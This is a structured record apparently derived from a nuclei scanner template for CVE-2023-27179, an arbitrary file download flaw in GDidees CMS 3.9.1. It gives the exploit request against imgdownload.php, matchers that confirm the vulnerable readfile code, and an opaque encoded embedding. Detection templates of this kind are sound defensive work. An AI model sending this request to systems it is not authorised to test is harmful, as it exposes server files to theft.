# Slot: 5a6c1bebecf5f632
## Domain
security/nuclei/high

## Invariant
GDidees CMS v3.9.1 - Arbitrary File Download

## Context
tags: cve2023, cve, packetstorm, file-download, gdidees, lfr, vuln
cwe: CWE-434
provenance: nuclei-templates/http/cves/2023/CVE-2023-27179.yaml

## Actions
- mimic:http_request method=GET paths=['{{BaseURL}}/_admin/imgdownload.php?filename=imgdownload.php']

## Gate
- word part=body values=['$filename=$_GET["filename"];', '@readfile($filename) OR die();'] cond=and
- word part=header values=['application/force-download'] cond=or
- status part=body values=[200] cond=or

## Embedding
7esB+B7o9QD1AgsGEwL1AwoA//4T/gP76QP/+//JCPz48gX9/AcKEA8S6v738fsQBQcCAQMJ8fYW+PgJAQDWFw0R+/j7B+79/BICCAH+/PnyBgT4APn6EATo9e8eAuYJBfr6f+3s7wQZBO/oFQMK+SXiC+gAAfEC/f0b7hUE9RUFFP0N+wYQBgT/+Q31CPb+AArrEwfxARcEBfgEFgX3DQb6/y364PgO/fwC/gz49ur1AwgD/QP3DwP78QoOAO7+APAM+/XvEPQyAgUN5gD/7e8A+u0RAN4IAgwI+fP59qL5/Pr98BL8CQsfC/Hx+QEB/vUUBPrpAgMEMAYF8AUaDNoJBPsVC/z+AQXlBgUABgn/+Aj7/Rb+8BH7/wryAvIHAg7sGwIDE/oHAQnwB/z4BA7+A/sC6wEO9Pby6/IeAqQJBQb+/BP46xH+9e4BCxEVAgvuAw81BPsC7g3zCPUCDv4LEwIQCATzCgMM/fEG9gkA+ADy9hEGAff8Agn2Ev/t

## Metadata
- source: marked
- severity: high
